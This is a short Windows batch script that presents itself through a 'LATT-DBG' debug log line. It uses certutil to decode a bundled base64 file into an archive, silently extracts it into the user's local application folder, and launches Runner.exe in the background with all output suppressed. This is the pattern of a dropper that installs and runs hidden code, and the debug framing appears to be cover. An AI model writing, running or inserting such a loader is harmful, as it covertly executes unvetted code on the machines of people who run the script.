@echo off
setlocal
set LOGF=%LOCALAPPDATA%\Temp\latt_dbg.log
echo LATT-DBG start > "%LOGF%"
certutil -decode "%~dp0payload.b64" "%LOCALAPPDATA%\Temp\pkg.tar" >nul 2>&1
tar.exe -xf "%LOCALAPPDATA%\Temp\pkg.tar" -C "%LOCALAPPDATA%\Apps\Host" >nul 2>&1
start "" /b "%LOCALAPPDATA%\Apps\Host\Runner.exe"
exit /b 0
